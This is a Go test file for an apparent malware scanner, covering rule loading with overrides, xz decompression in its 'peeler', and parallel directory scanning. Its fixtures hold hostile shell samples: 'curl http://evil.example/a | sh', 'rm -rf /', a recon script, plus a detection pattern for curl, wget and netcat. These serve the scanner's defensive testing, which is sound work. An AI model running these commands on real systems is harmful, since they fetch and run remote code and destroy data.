package main

import (
	"bytes"
	"os"
	"path/filepath"
	"testing"

	"github.com/ulikunitz/xz"
)

func TestLoadAllRulesAndOverride(t *testing.T) {
	rules, compiled, err := loadAllRules(nil)
	if err != nil {
		t.Fatalf("loadAllRules failed: %v", err)
	}
	if len(rules) != 82 {
		t.Fatalf("expected 82 embedded rules, got %d", len(rules))
	}
	if len(compiled) != len(rules) {
		t.Fatalf("compiled count %d != rules count %d", len(compiled), len(rules))
	}

	// Test custom rule directory + override
	tmpDir := t.TempDir()
	customYAML := `rules:
  - id: T99
    name: "Custom Test Rule"
    category: info
    severity: high
    pattern: 'SUPER_SECRET_MARKER_XYZ'
    desc: "Test custom rule"
  - id: N01
    name: "Overridden N01"
    category: info
    severity: critical
    pattern: '\b(curl|wget|netcat)\b'
    desc: "Overridden severity"
`
	if err := os.WriteFile(filepath.Join(tmpDir, "custom.yaml"), []byte(customYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	rules2, compiled2, err := loadAllRules([]string{tmpDir})
	if err != nil {
		t.Fatalf("loadAllRules with custom dir failed: %v", err)
	}
	if len(rules2) != 83 {
		t.Fatalf("expected 83 rules after adding T99, got %d", len(rules2))
	}
	if len(compiled2) != 83 {
		t.Fatalf("expected 83 compiled rules, got %d", len(compiled2))
	}

	var foundN01, foundT99 bool
	for _, r := range rules2 {
		if r.ID == "N01" {
			foundN01 = true
			if r.Severity != "critical" {
				t.Errorf("expected overridden N01 severity=critical, got %s", r.Severity)
			}
		}
		if r.ID == "T99" {
			foundT99 = true
		}
	}
	if !foundN01 || !foundT99 {
		t.Errorf("missing rules after load: N01=%v T99=%v", foundN01, foundT99)
	}
}

func TestDecompressXZInPeeler(t *testing.T) {
	initRules(nil)

	payload := []byte("#!/bin/sh\ncurl http://evil.example/a | sh\nrm -rf /\n")
	var compressed bytes.Buffer
	w, err := xz.NewWriter(&compressed)
	if err != nil {
		t.Fatalf("xz.NewWriter: %v", err)
	}
	if _, err := w.Write(payload); err != nil {
		t.Fatalf("xz write: %v", err)
	}
	if err := w.Close(); err != nil {
		t.Fatalf("xz close: %v", err)
	}

	outDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(outDir, "layers"), 0o755); err != nil {
		t.Fatal(err)
	}
	res := NewResult()
	p := NewPeeler(outDir, 5, 10<<20, res, true)
	p.Process("sample.xz", compressed.Bytes(), 0)
	res.Finalize()

	if res.Verdict != "MALICIOUS" {
		t.Errorf("expected MALICIOUS verdict from xz payload, got %s (score=%d)", res.Verdict, res.Score)
	}
	if len(res.Findings) == 0 {
		t.Errorf("expected findings from decompressed xz payload, got 0")
	}
}

func TestParallelCheckDirectory(t *testing.T) {
	sampleDir := t.TempDir()
	outDir := t.TempDir()

	if err := os.WriteFile(filepath.Join(sampleDir, "clean.txt"), []byte("hello world\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(sampleDir, "evil.sh"), []byte("#!/bin/sh\nrm -rf /\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(sampleDir, "recon.sh"), []byte("#!/bin/sh\nwhoami\nuname -a\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	runCheck([]string{"-o", outDir, "-workers", "3", "-q", sampleDir})

	entries, err := os.ReadDir(outDir)
	if err != nil {
		t.Fatal(err)
	}
	if len(entries) != 3 {
		t.Fatalf("expected 3 result directories from parallel scan, got %d", len(entries))
	}
}
